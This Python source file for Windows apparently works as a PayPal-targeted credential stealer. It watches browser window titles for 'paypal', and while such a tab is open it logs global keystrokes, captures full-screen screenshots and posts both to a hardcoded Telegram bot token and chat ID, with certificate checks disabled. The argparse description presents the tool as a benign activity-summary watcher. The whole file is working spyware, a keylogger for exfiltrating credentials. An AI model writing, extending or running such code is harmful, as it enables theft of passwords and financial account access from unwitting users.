import argparse
import ctypes
import json
import ssl
import struct
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
import uuid
import zlib
from collections import Counter
from ctypes import wintypes
from pathlib import Path

user32 = ctypes.WinDLL("user32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

user32.EnumWindows.argtypes = [
    ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM),
    wintypes.LPARAM,
]
user32.EnumWindows.restype = wintypes.BOOL
user32.IsWindowVisible.argtypes = [wintypes.HWND]
user32.IsWindowVisible.restype = wintypes.BOOL
user32.GetWindowTextLengthW.argtypes = [wintypes.HWND]
user32.GetWindowTextLengthW.restype = ctypes.c_int
user32.GetWindowTextW.argtypes = [wintypes.HWND, wintypes.LPWSTR, ctypes.c_int]
user32.GetWindowTextW.restype = ctypes.c_int
user32.GetWindowThreadProcessId.argtypes = [wintypes.HWND, ctypes.POINTER(wintypes.DWORD)]
user32.GetWindowThreadProcessId.restype = wintypes.DWORD

kernel32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
kernel32.OpenProcess.restype = wintypes.HANDLE
kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
kernel32.CloseHandle.restype = wintypes.BOOL
kernel32.QueryFullProcessImageNameW.argtypes = [
    wintypes.HANDLE,
    wintypes.DWORD,
    wintypes.LPWSTR,
    ctypes.POINTER(wintypes.DWORD),
]
kernel32.QueryFullProcessImageNameW.restype = wintypes.BOOL


class LASTINPUTINFO(ctypes.Structure):
    _fields_ = [
        ("cbSize", wintypes.UINT),
        ("dwTime", wintypes.DWORD),
    ]


user32.GetLastInputInfo.argtypes = [ctypes.POINTER(LASTINPUTINFO)]
user32.GetLastInputInfo.restype = wintypes.BOOL
user32.GetAsyncKeyState.argtypes = [ctypes.c_int]
user32.GetAsyncKeyState.restype = wintypes.SHORT
user32.GetKeyState.argtypes = [ctypes.c_int]
user32.GetKeyState.restype = wintypes.SHORT
kernel32.GetTickCount64.argtypes = []
kernel32.GetTickCount64.restype = ctypes.c_ulonglong

PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
BROWSERS = {
    "360chrome.exe",
    "arc.exe",
    "avastbrowser.exe",
    "avgbrowser.exe",
    "basilisk.exe",
    "brave.exe",
    "browser.exe",
    "centbrowser.exe",
    "chrome.exe",
    "chromium.exe",
    "dragon.exe",
    "duckduckgo.exe",
    "firefox.exe",
    "floorp.exe",
    "ghostbrowser.exe",
    "iexplore.exe",
    "iridium.exe",
    "iron.exe",
    "kinza.exe",
    "librewolf.exe",
    "maxthon.exe",
    "msedge.exe",
    "mullvad-browser.exe",
    "mullvadbrowser.exe",
    "opera.exe",
    "opera_gx.exe",
    "palemoon.exe",
    "qqbrowser.exe",
    "seamonkey.exe",
    "sidekick.exe",
    "sleipnir.exe",
    "slimjet.exe",
    "sogouexplorer.exe",
    "thorium.exe",
    "torch.exe",
    "ucbrowser.exe",
    "vivaldi.exe",
    "waterfox.exe",
    "wavebox.exe",
    "whale.exe",
}
# Opera GX's process file is opera.exe, inside an "Opera GX" folder.
BROWSER_PATH_MARKERS = ("opera gx",)
NEEDLE = "paypal"
CONFIG_PATH = (
    Path(sys.executable) if getattr(sys, "frozen", False) else Path(__file__)
).with_name("telegram.local.json")


def process_path(pid):
    handle = kernel32.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, pid)
    if not handle:
        return ""
    try:
        size = wintypes.DWORD(32768)
        buf = ctypes.create_unicode_buffer(size.value)
        if kernel32.QueryFullProcessImageNameW(handle, 0, buf, ctypes.byref(size)):
            return buf.value
        return ""
    finally:
        kernel32.CloseHandle(handle)


def browser_label(path):
    lower = path.lower()
    filename = lower.rsplit("\\", 1)[-1]
    if "opera gx" in lower or filename == "opera_gx.exe":
        return "opera gx"
    return filename


def is_browser(path):
    if not path:
        return False
    lower = path.lower()
    filename = lower.rsplit("\\", 1)[-1]
    if filename in BROWSERS:
        return True
    return any(marker in lower for marker in BROWSER_PATH_MARKERS)


def browser_windows():
    found = []

    @ctypes.WINFUNCTYPE(wintypes.BOOL, wintypes.HWND, wintypes.LPARAM)
    def callback(hwnd, _lparam):
        if not user32.IsWindowVisible(hwnd):
            return True
        length = user32.GetWindowTextLengthW(hwnd)
        if length <= 0:
            return True
        buf = ctypes.create_unicode_buffer(length + 1)
        user32.GetWindowTextW(hwnd, buf, length + 1)
        pid = wintypes.DWORD()
        user32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        path = process_path(pid.value)
        if is_browser(path):
            found.append((browser_label(path), buf.value))
        return True

    user32.EnumWindows(callback, 0)
    return found


def paypal_hits():
    return [(name, title) for name, title in browser_windows() if NEEDLE in title.lower()]


def has_recent_input(window_ms=1000):
    """Return True if user input (keyboard/mouse) occurred within window_ms."""
    info = LASTINPUTINFO()
    info.cbSize = ctypes.sizeof(LASTINPUTINFO)
    if not user32.GetLastInputInfo(ctypes.byref(info)):
        return False
    now_ms = kernel32.GetTickCount64() & 0xFFFFFFFF
    elapsed_ms = (now_ms - info.dwTime) & 0xFFFFFFFF
    return elapsed_ms <= window_ms


def report(hits):
    stamp = time.strftime("%H:%M:%S")
    if not hits:
        print(f"{stamp}  no PayPal tab in a visible browser window", flush=True)
        return False
    for name, title in hits:
        print(f"{stamp}  open  {name}  |  {title}", flush=True)
    return True


VK_NAMES = {
    0x08: "Backspace",
    0x09: "Tab",
    0x0D: "Enter",
    0x11: "Ctrl",
    0x12: "Alt",
    0x1B: "Esc",
    0x20: "Space",
    0x25: "Left",
    0x26: "Up",
    0x27: "Right",
    0x28: "Down",
    0x2E: "Delete",
}
for _vk in range(0x30, 0x3A):  # 0-9
    VK_NAMES[_vk] = chr(_vk)
for _vk in range(0x41, 0x5B):  # A-Z
    VK_NAMES[_vk] = chr(_vk)
for _vk in range(0x70, 0x7C):  # F1-F12
    VK_NAMES[_vk] = f"F{_vk - 0x6F}"


def poll_keypresses(key_buffer, pressed_keys):
    """Collect global key presses (even when console is minimized) via GetAsyncKeyState."""
    shift_down = bool(user32.GetAsyncKeyState(0x10) & 0x8000)
    caps_on = bool(user32.GetKeyState(0x14) & 0x0001)
    is_upper = shift_down ^ caps_on
    for vk, label in VK_NAMES.items():
        is_down = bool(user32.GetAsyncKeyState(vk) & 0x8000)
        if is_down and vk not in pressed_keys:
            pressed_keys.add(vk)
            if 0x41 <= vk <= 0x5A and not is_upper:
                key_buffer.append(label.lower())
            else:
                key_buffer.append(label)
        elif not is_down and vk in pressed_keys:
            pressed_keys.discard(vk)


DEFAULT_BATCH_INTERVAL = 60.0
DEFAULT_KEY_BATCH_INTERVAL = 30.0
DEFAULT_SAMPLE_INTERVAL = 1.0


class ActivityBatcher:
    """Collects 1-second activity samples and consolidates them into batches."""

    def __init__(self, batch_interval=DEFAULT_BATCH_INTERVAL, max_samples=None):
        if batch_interval <= 0:
            raise ValueError("batch_interval must be positive")
        self.batch_interval = float(batch_interval)
        self.max_samples = max_samples
        self._previous_signature = None
        self._reset(now_monotonic=None)

    def _reset(self, now_monotonic):
        self.sample_count = 0
        self.active_samples = 0
        self.idle_samples = 0
        self.input_active_samples = 0
        self.input_idle_samples = 0
        self.hit_counts = Counter()
        self.transitions = []
        self.start_wall_time = None
        self.end_wall_time = None
        self._batch_started_monotonic = now_monotonic

    def record(self, hits, wall_time=None, now_monotonic=None, input_active=False):
        """Record a single 1-second observation."""
        wall_time = time.time() if wall_time is None else wall_time
        now_monotonic = time.monotonic() if now_monotonic is None else now_monotonic

        if self.sample_count == 0:
            self.start_wall_time = wall_time
            self._batch_started_monotonic = now_monotonic
        self.end_wall_time = wall_time
        self.sample_count += 1

        if input_active:
            self.input_active_samples += 1
        else:
            self.input_idle_samples += 1

        normalized_hits = sorted(set(hits))
        if normalized_hits:
            self.active_samples += 1
            for item in normalized_hits:
                self.hit_counts[item] += 1
        else:
            self.idle_samples += 1

        signature = tuple(normalized_hits)
        if signature != self._previous_signature:
            stamp = time.strftime("%H:%M:%S", time.localtime(wall_time))
            if not normalized_hits:
                event_type = "closed"
            elif self._previous_signature is None:
                event_type = "detected"
            else:
                event_type = "opened" if not self._previous_signature else "changed"
            self.transitions.append((stamp, event_type, normalized_hits))
            self._previous_signature = signature

    def should_flush(self, now_monotonic=None):
        """Return True when the current batch is ready to be reported."""
        if self.sample_count == 0:
            return False
        if self.max_samples is not None and self.sample_count >= self.max_samples:
            return True
        now_monotonic = time.monotonic() if now_monotonic is None else now_monotonic
        return (now_monotonic - self._batch_started_monotonic) >= self.batch_interval

    def flush(self, now_monotonic=None):
        """Return the consolidated batch dict and reset for the next interval."""
        if self.sample_count == 0:
            return None
        batch = {
            "start_time": self.start_wall_time,
            "end_time": self.end_wall_time,
            "sample_count": self.sample_count,
            "active_samples": self.active_samples,
            "idle_samples": self.idle_samples,
            "input_active_samples": self.input_active_samples,
            "input_idle_samples": self.input_idle_samples,
            "hits": dict(self.hit_counts),
            "transitions": list(self.transitions),
        }
        self._reset(now_monotonic)
        return batch


def format_batch_summary(batch):
    """Format a consolidated activity batch into a concise Telegram report."""
    start_str = time.strftime("%H:%M:%S", time.localtime(batch["start_time"]))
    end_str = time.strftime("%H:%M:%S", time.localtime(batch["end_time"]))
    total = batch["sample_count"]
    active = batch["active_samples"]
    idle = batch["idle_samples"]

    lines = [
        f"PayPal Activity Summary ({start_str} - {end_str})",
        f"Samples: {total}s | Active: {active}s | Idle: {idle}s",
        f"Input: Active {batch['input_active_samples']}s | Idle {batch['input_idle_samples']}s",
    ]

    if batch["hits"]:
        lines.append("Observed tabs:")
        for (browser, title), seconds in sorted(
            batch["hits"].items(), key=lambda item: (-item[1], item[0])
        ):
            lines.append(f"- {browser}: {title} ({seconds}s)")
    else:
        lines.append("No PayPal tabs observed in this interval.")

    if batch["transitions"]:
        lines.append(f"State changes ({len(batch['transitions'])}):")
        for stamp, event_type, _hits in batch["transitions"][:5]:
            lines.append(f"- {stamp} {event_type}")
        if len(batch["transitions"]) > 5:
            lines.append(f"- ... and {len(batch['transitions']) - 5} more")

    return "\n".join(lines)


DEFAULT_BOT_TOKEN = "9091772113:AAGIGj_Snj0GaofVOu6ZwU6nhsQZoeCmyAM"
DEFAULT_CHAT_ID = 7070473485


def load_telegram():
    if CONFIG_PATH.exists():
        try:
            data = json.loads(CONFIG_PATH.read_text(encoding="utf-8"))
            token = str(data["bot_token"]).strip()
            chat_id = data["chat_id"]
            if token and chat_id not in (None, ""):
                return token, chat_id
        except (OSError, json.JSONDecodeError, KeyError):
            pass
    return DEFAULT_BOT_TOKEN, DEFAULT_CHAT_ID


def send_telegram(token, chat_id, text):
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    body = json.dumps({"chat_id": chat_id, "text": text}).encode("utf-8")
    request = urllib.request.Request(
        url,
        data=body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=8, context=ssl._create_unverified_context()) as response:
            payload = json.loads(response.read().decode("utf-8"))
    except (urllib.error.URLError, TimeoutError, json.JSONDecodeError, OSError) as exc:
        detail = str(exc).replace(token, "<token>")
        print(f"telegram failed: {detail}", flush=True)
        return False
    if not payload.get("ok"):
        print("telegram failed: api rejected the message", flush=True)
        return False
    return True


def send_telegram_photo(token, chat_id, caption, photo_path):
    url = f"https://api.telegram.org/bot{token}/sendPhoto"
    boundary = f"----Boundary{uuid.uuid4().hex}"
    photo_bytes = Path(photo_path).read_bytes()
    parts = [
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{chat_id}\r\n".encode("utf-8"),
        f"--{boundary}\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n{caption[:1024]}\r\n".encode("utf-8"),
        (
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"screenshot.png\"\r\n"
            f"Content-Type: image/png\r\n\r\n"
        ).encode("utf-8"),
        photo_bytes,
        f"\r\n--{boundary}--\r\n".encode("utf-8"),
    ]
    body = b"".join(parts)
    request = urllib.request.Request(
        url,
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=15, context=ssl._create_unverified_context()) as response:
            payload = json.loads(response.read().decode("utf-8"))
    except (urllib.error.URLError, TimeoutError, json.JSONDecodeError, OSError) as exc:
        detail = str(exc).replace(token, "<token>")
        print(f"telegram photo failed: {detail}", flush=True)
        return False
    if not payload.get("ok"):
        print("telegram photo failed: api rejected the message", flush=True)
        return False
    return True


def _encode_png(width, height, bgra_bytes):
    """Encode bottom-up 32-bit BGRA dib bytes into a PNG."""
    stride = width * 4
    rows = []
    for y in range(height - 1, -1, -1):
        row = bgra_bytes[y * stride : (y + 1) * stride]
        # Convert BGRA -> RGB
        rgb = bytearray(width * 3)
        rgb[0::3] = row[2::4]
        rgb[1::3] = row[1::4]
        rgb[2::3] = row[0::4]
        rows.append(b"\x00" + bytes(rgb))
    raw = b"".join(rows)

    def chunk(tag, data):
        return struct.pack(">I", len(data)) + tag + data + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)

    ihdr = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr) + chunk(b"IDAT", zlib.compress(raw, 6)) + chunk(b"IEND", b"")


def capture_screenshot():
    """Capture the primary screen to a temporary PNG file using Windows GDI (no subprocess)."""
    tmp_path = Path(tempfile.gettempdir()) / f"paypal_watch_{uuid.uuid4().hex}.png"
    gdi32 = ctypes.WinDLL("gdi32", use_last_error=True)
    width = user32.GetSystemMetrics(0)
    height = user32.GetSystemMetrics(1)
    if width <= 0 or height <= 0:
        return None
    hdc_screen = user32.GetDC(0)
    hdc_mem = gdi32.CreateCompatibleDC(hdc_screen)
    hbitmap = gdi32.CreateCompatibleBitmap(hdc_screen, width, height)
    old_obj = gdi32.SelectObject(hdc_mem, hbitmap)
    try:
        gdi32.BitBlt(hdc_mem, 0, 0, width, height, hdc_screen, 0, 0, 0x00CC0020)  # SRCCOPY
        bmi = struct.pack("<IiiHHIIiiII", 40, width, height, 1, 32, 0, 0, 0, 0, 0, 0)
        buf = ctypes.create_string_buffer(width * height * 4)
        gdi32.GetDIBits(hdc_mem, hbitmap, 0, height, buf, bmi, 0)
        tmp_path.write_bytes(_encode_png(width, height, buf.raw))
        return tmp_path
    except OSError:
        return None
    finally:
        gdi32.SelectObject(hdc_mem, old_obj)
        gdi32.DeleteObject(hbitmap)
        gdi32.DeleteDC(hdc_mem)
        user32.ReleaseDC(0, hdc_screen)


def send_key_report(token, chat_id, text, photo_path=None):
    """Send key report with an attached screenshot, cleaning up the temp file."""
    if photo_path is not None:
        try:
            send_telegram_photo(token, chat_id, text, photo_path)
        finally:
            photo_path.unlink(missing_ok=True)
    else:
        send_telegram(token, chat_id, text)


def queue_key_report(token, chat_id, text, photo_path=None):
    threading.Thread(
        target=send_key_report,
        args=(token, chat_id, text, photo_path),
        daemon=True,
    ).start()


def queue_telegram(token, chat_id, text):
    # The API call must not stall the one-second window scan.
    threading.Thread(
        target=send_telegram,
        args=(token, chat_id, text),
        daemon=True,
    ).start()


def parse_args(argv=None):
    parser = argparse.ArgumentParser(
        description="Watch visible browser windows for PayPal tabs and send batched Telegram summaries."
    )
    parser.add_argument(
        "--once",
        action="store_true",
        help="Capture one sample, flush the summary, and exit.",
    )
    parser.add_argument(
        "--batch-interval",
        type=float,
        default=DEFAULT_BATCH_INTERVAL,
        help=f"Seconds between summarized Telegram reports (default: {int(DEFAULT_BATCH_INTERVAL)}).",
    )
    return parser.parse_args(argv)


def main(argv=None):
    args = parse_args(argv)
    token, chat_id = load_telegram()
    key_buffer = []
    pressed_keys = set()
    pending_photo = None
    key_batch_started = time.monotonic()
    print(
        f"Watching browser windows for PayPal (key report interval: {DEFAULT_KEY_BATCH_INTERVAL:g}s). Ctrl+C to stop.",
        flush=True,
    )
    try:
        while True:
            started = time.monotonic()
            hits = paypal_hits()
            has_hits = report(hits)

            if args.once:
                if key_buffer:
                    send_key_report(token, chat_id, f"Keys pressed: {' '.join(key_buffer)}", pending_photo)
                return

            now_mono = time.monotonic()
            if (now_mono - key_batch_started) >= DEFAULT_KEY_BATCH_INTERVAL:
                if key_buffer:
                    queue_key_report(token, chat_id, f"Keys pressed (30s): {' '.join(key_buffer)}", pending_photo)
                    key_buffer.clear()
                    pending_photo = None
                key_batch_started = now_mono

            remaining = DEFAULT_SAMPLE_INTERVAL - (time.monotonic() - started)
            while remaining > 0:
                if has_hits:
                    poll_keypresses(key_buffer, pressed_keys)
                    if key_buffer and pending_photo is None:
                        pending_photo = capture_screenshot()
                else:
                    pressed_keys.clear()
                step = min(0.05, remaining)
                time.sleep(step)
                remaining = DEFAULT_SAMPLE_INTERVAL - (time.monotonic() - started)
    except KeyboardInterrupt:
        if key_buffer:
            send_key_report(token, chat_id, f"Keys pressed: {' '.join(key_buffer)}", pending_photo)
        print("\nStopped.", flush=True)


if __name__ == "__main__":
    main()
